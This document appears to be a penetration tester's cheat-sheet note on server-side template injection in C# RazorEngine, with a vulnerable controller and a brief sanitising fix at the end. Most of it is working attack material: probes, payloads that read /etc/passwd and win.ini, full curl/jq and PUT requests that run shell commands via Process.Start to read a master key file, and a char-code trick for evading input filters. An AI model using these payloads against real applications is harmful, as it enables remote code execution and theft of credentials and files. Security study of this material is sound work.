





# SSTI



## RazorEngine

```C#
//Controller

[HttpPost("{id}/preview")]
public async Task<IActionResult> Preview(Guid id, PreviewRequest req)
{
    //controllable Email Template
    var template = await db.EmailTemplates.FindAsync(id);
    ...
    var rendered = renderer.Render(template.Body, model);
    return Ok(new { subject = template.Subject, body = rendered });
}

...

//Services
public string Render(string templateBody, EmailTemplateModel model)
{
    var compiled = _engine.Compile<RazorEngineTemplateBase<EmailTemplateModel>>(templateBody);
    return compiled.Run(instance => { instance.Model = model; });
}
```

- RazorEngine accepts blocks of code where it compiles and [executes as C# code](https://www.schtech.co.uk/razor-pages-ssti-rce/).

- Detect with something like `@(7*7)` or `@System.Environment.MachineName`

- Read files with
  - `@System.IO.File.ReadAllText(@"C:\Windows\win.ini")`
  - `@System.IO.File.ReadAllText("/etc/passwd")`

- Can prepend a single `@` before a command or build blocks with `@{}`

- here json data need to POST on the target so jq will
```bash
$ jq -n --arg body 'hello @{
    var psi = new System.Diagnostics.ProcessStartInfo();
    psi.FileName = "sh";psi.Arguments = "-c \"cat /tmp/masterkey.txt\";";
    psi.RedirectStandardOutput = true;
    psi.UseShellExecute = false;

    var p = System.Diagnostics.Process.Start(psi);
    var result = p.StandardOutput.ReadToEnd();
    p.WaitForExit();
}

@result' \
  '{
    Name: "abaaa",
    Description: "a",
    Subject: "a",
    Body: $body
  }' | curl -X POST -H "Authorization: bearer token"  http://serv.com/1/preview -H "Content-Type: application/json"  --data-binary @-
```

```bash
PUT /api/notifications/noti/{id}
Authorization: Bearer <admin-token>
Content-Type: application/json

{
  "name": "test",
  "description": "test",
  "subject": "Test",
  "body": "@{ var psi = new System.Diagnostics.ProcessStartInfo(\"/bin/cat\", \"/tmp/masterkey.txt\") { RedirectStandardOutput = true, UseShellExecute = false }; var p = System.Diagnostics.Process.Start(psi); var output = p.StandardOutput.ReadToEnd(); p.WaitForExit(); }@output"
}
```


#### Bypass filters

- Input could be fitlered by strings so build commands from charcodes

`@{string x=null;int[]l={119,104,111,97,109,105};foreach(int c in l){x+=((char)c).ToString();};}@x`

- Replace the desired var with x from above

`@System.Diagnostics.Process.Start(PROGRAM_var ,COMMAND_var);`

- Program should be a system binary.


#### Fix 

- A codebase is vulnerable if the template is generated dynamically using user input.

- A fix would be to not embed user data in the template, rather replace its occurance with the user provided value sanitized


```C#
    private string ReplacePlaceholders(string template, Dictionary<string, string> data)
    {
        string result = template;
        foreach (var kvp in data)
        {
            result = result.Replace($"{{{{{kvp.Key}}}}}", SanitizeString(kvp.Value));
        }
        return result;
    }
```